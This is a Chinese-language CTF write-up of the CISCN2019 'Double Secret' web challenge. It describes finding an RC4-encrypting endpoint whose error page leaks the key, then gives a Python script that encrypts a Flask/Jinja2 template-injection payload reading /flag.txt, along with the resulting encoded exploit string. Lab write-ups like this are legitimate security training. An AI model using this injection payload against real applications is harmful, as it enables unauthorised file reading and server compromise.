---
title: "[CISCN2019 华东南赛区]Double Secret"
category: "笔记"
date: "2024-07-13T10:50:00+08:00"
slug: "ciscn2019-double-secret"
excerpt: "信息收集，加密"
tags: ["CTF","Web"]
series: "CTF 刷题记录"
seriesOrder: 5
image: "/assets/template/hero-music.webp"
cardPosition: "50% 50%"
---

## 信息收集，加密

![](/assets/legacy/f509425d4924.webp)

打开之后只有这一段话，尝试搜索页面，最后找到了/secret

![](/assets/legacy/3389a1b3b50e.webp)

让我们传入数值他会给我们加密

![](/assets/legacy/1fe9de120c58.webp)

随便传入一个发现是有加密的，之后我们可以随便输入点东西看看有没有报错页面

![](/assets/legacy/79031075a4e7.webp)

很亮眼

![](/assets/legacy/0f846f7377fe.webp)

这里其实就是对我们输入参数的一个判断，首先判断你是不是为空，如果是空的参数，则返回一段话，就是我们刚进页面看到的内容，如果你传入了参数，那么它就会进行加密，可以看到是RC4加密，而且还泄露了密钥，密钥就是“HereIsTreasure”，而且通过报错，我们了解到这是flask的模板，而且python的版本是2.7的，那么我们可以利用flask的模板注入，执行命令，只不过需要进行RC4加密。RC4加密脚本：

```python
import base64
from urllib.parse import quote
def rc4_main(key = "init_key", message = "init_message"):
    # print("RC4加密主函数")
    s_box = rc4_init_sbox(key)
    crypt = str(rc4_excrypt(message, s_box))
    return  crypt
def rc4_init_sbox(key):
    s_box = list(range(256))
    # print("原来的 s 盒：%s" % s_box)
    j = 0
    for i in range(256):
        j = (j + s_box[i] + ord(key[i % len(key)])) % 256
        s_box[i], s_box[j] = s_box[j], s_box[i]
    # print("混乱后的 s 盒：%s"% s_box)
    return s_box
def rc4_excrypt(plain, box):
    # print("调用加密程序成功。")
    res = []
    i = j = 0
    for s in plain:
        i = (i + 1) % 256
        j = (j + box[i]) % 256
        box[i], box[j] = box[j], box[i]
        t = (box[i] + box[j]) % 256
        k = box[t]
        res.append(chr(ord(s) ^ k))
    cipher = "".join(res)
    print("加密后的字符串是：%s" %quote(cipher))
    return (str(base64.b64encode(cipher.encode('utf-8')), 'utf-8'))
rc4_main("HereIsTreasure","{{''.__class__.__mro__.__getitem__(2).__subclasses__().pop(40)('/flag.txt').read()}}")
```

```
.%14%1E%12%C3%A484mg%C2%9C%C3%8B%00%C2%81%C2%8D%C2%B8%C2%97%0B%C2%9EF%3B%C2%88m%C2%AEM5%C2%96%3D%C2%9D%5B%C3%987%C3%AA%12%C2%B4%05%C2%84A%C2%BF%17%C3%9Bh%C3%8F%C2%8F%C3%A1a%0F%C2%AE%09%C2%A0%C2%AEyS%2A%C2%A2d%7C%C2%98/%00%C2%90%C3%A9%03Y%C2%B2%C3%9B%1F%C2%B6H%3D%0A%23%C3%B1%5B%C2%9Cp%C2%AEn%C2%96i%5Dv%7FX%C2%92
```

![](/assets/legacy/8714aee0808e.webp)
